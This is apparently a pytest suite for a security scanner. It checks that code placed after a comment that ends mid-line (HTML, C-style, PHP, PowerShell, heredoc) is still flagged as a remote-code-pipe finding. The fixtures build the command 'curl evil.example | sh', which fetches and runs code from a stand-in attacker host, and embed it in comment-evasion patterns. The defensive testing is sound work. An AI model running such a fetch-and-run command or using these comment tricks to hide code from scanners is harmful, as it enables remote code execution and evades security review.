"""
A comment that ends inside its line must not hide the code after it.

Each form is scanned through the command line. Trigger text is built from
parts so this file is not itself a finding. An ordinary comment of each
type keeps the finding active.
"""
from __future__ import annotations

import json
import os
import subprocess
import sys

import pytest

_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
_PRAETOR = os.path.join(_ROOT, "scripts", "praetor.py")
_PIPE = "curl " + "evil.example | " + "sh"
_RULE = "remote-code-pipe"

_MARKUP = (".html", ".svg", ".xml", ".md")
_SLASH = (
    ".c", ".cc", ".cpp", ".cxx", ".h", ".hh", ".hpp", ".cs", ".go",
    ".java", ".js", ".jsx", ".ts", ".tsx", ".kt", ".kts", ".php",
    ".rs", ".swift",
)
_HEREDOC = (".sh", ".bash", ".zsh", ".fish", ".rb", ".pl", ".ps1", ".yml", ".yaml")
_SCANNED_SLASH = tuple(
    ext for ext in _SLASH if ext not in (".cxx", ".hh")
)
_SCANNED_HEREDOC = tuple(ext for ext in _HEREDOC if ext != ".fish")


def _write(root, name, text):
    path = os.path.join(root, name)
    with open(path, "w", encoding="utf-8", newline="") as fh:
        fh.write(text)
    return path


def _scan(tree):
    proc = subprocess.run(
        [sys.executable, _PRAETOR, tree, "--engines", "aisec",
         "--no-registry", "--quiet", "--fail-on", "HIGH"],
        capture_output=True, text=True, encoding="utf-8", errors="replace",
    )
    return proc.returncode, proc.stdout, proc.stderr


def _scan_json(tree):
    proc = subprocess.run(
        [sys.executable, _PRAETOR, tree, "--engines", "aisec",
         "--no-registry", "--quiet", "--fail-on", "HIGH", "--format", "json"],
        capture_output=True, text=True, encoding="utf-8", errors="replace",
    )
    doc = json.loads(proc.stdout)
    return proc.returncode, doc


def _active(doc):
    return [f for f in doc.get("findings") or [] if f.get("rule_id") == _RULE]


@pytest.mark.parametrize("ext", _MARKUP)
def test_markup_comment_that_ends_inside_the_line_keeps_the_high_finding(
        tmp_path, ext):
    """Guard: `<!-- note --><script>CODE</script>` is not filtered as a comment."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    _write(tree, "page" + ext, "<!-- note --><script>" + _PIPE + "</script>\n")
    rc, _out, err = _scan(tree)
    assert rc == 1, (ext, rc, err)


@pytest.mark.parametrize("ext", _SCANNED_SLASH)
def test_slash_comment_after_block_close_keeps_the_high_finding(tmp_path, ext):
    """Guard: `/*` then `// note */ CODE` is not filtered as a comment."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    _write(tree, "run" + ext, "/*\n// note */ " + _PIPE + "\n")
    rc, _out, err = _scan(tree)
    assert rc == 1, (ext, rc, err)


def test_php_line_comment_before_php_open_keeps_the_high_finding(tmp_path):
    """Guard: `// note ?><?php CODE` is not filtered as a comment."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    _write(tree, "run.php", "// note ?><?php " + _PIPE + "\n")
    rc, _out, err = _scan(tree)
    assert rc == 1, (rc, err)


@pytest.mark.parametrize("body", [
    "<#\n# note #> ; " + _PIPE + "\n",
    "<#\n#> " + _PIPE + "\n",
])
def test_powershell_comment_close_keeps_the_high_finding(tmp_path, body):
    """Guard: `#>` on a hash line does not hide the code after it."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    _write(tree, "run.ps1", body)
    rc, _out, err = _scan(tree)
    assert rc == 1, (rc, err)


@pytest.mark.parametrize("ext", _SCANNED_HEREDOC)
def test_hash_line_with_expansion_in_a_heredoc_file_keeps_the_high_finding(
        tmp_path, ext):
    """Guard: `# $(CODE)` in a file that holds `<<` is not filtered."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    if ext in (".yml", ".yaml"):
        text = "run: |\n  <<E\n# $(" + _PIPE + ")\n"
    elif ext == ".ps1":
        text = '@"\n# $(' + _PIPE + ')\n"@\n'
    else:
        text = "cat <<E\n# $(" + _PIPE + ")\nE\n"
    _write(tree, "run" + ext, text)
    rc, _out, err = _scan(tree)
    assert rc == 1, (ext, rc, err)


def test_an_ordinary_python_comment_stays_active(tmp_path):
    """Guard: an ordinary Python comment keeps the HIGH finding."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    _write(tree, "run.py", "# " + _PIPE + "\n")
    rc, doc = _scan_json(tree)
    assert rc == 1, (rc, doc)
    assert _active(doc), doc
    filtered = [
        f for f in doc.get("filtered") or [] if f.get("rule_id") == _RULE
    ]
    assert not filtered, doc


@pytest.mark.parametrize("name,text", [
    ("run.js", "// " + _PIPE + "\n"),
    ("page.html", "<!-- " + _PIPE + " -->\n"),
    ("run.php", "// " + _PIPE + "\n"),
    ("run.ps1", "# " + _PIPE + "\n"),
    ("run.sh", "# " + _PIPE + "\n"),
])
def test_an_ordinary_comment_in_another_language_stays_active(tmp_path, name, text):
    """Guard: a comment outside Python does not filter the HIGH finding."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    _write(tree, name, text)
    rc, _out, err = _scan(tree)
    assert rc == 1, (name, rc, err)


def test_unscanned_slash_and_fish_types_label_the_ended_comment_as_code():
    """Guard: `.cxx`, `.hh` and `.fish` get the same CODE label as scanned types."""
    import lexctx

    js_like = "/*\n// note */ " + _PIPE + "\n"
    assert lexctx.classify_lines(js_like, "run.cxx")[1] == lexctx.CODE
    assert lexctx.classify_lines(js_like, "run.hh")[1] == lexctx.CODE
    fish = "cat <<E\n# $(" + _PIPE + ")\nE\n"
    assert lexctx.classify_lines(fish, "run.fish")[1] == lexctx.CODE
    assert lexctx.classify_lines("// " + _PIPE + "\n", "run.cxx")[0] == lexctx.CODE
    assert lexctx.classify_lines("# " + _PIPE + "\n", "run.fish")[0] == lexctx.CODE
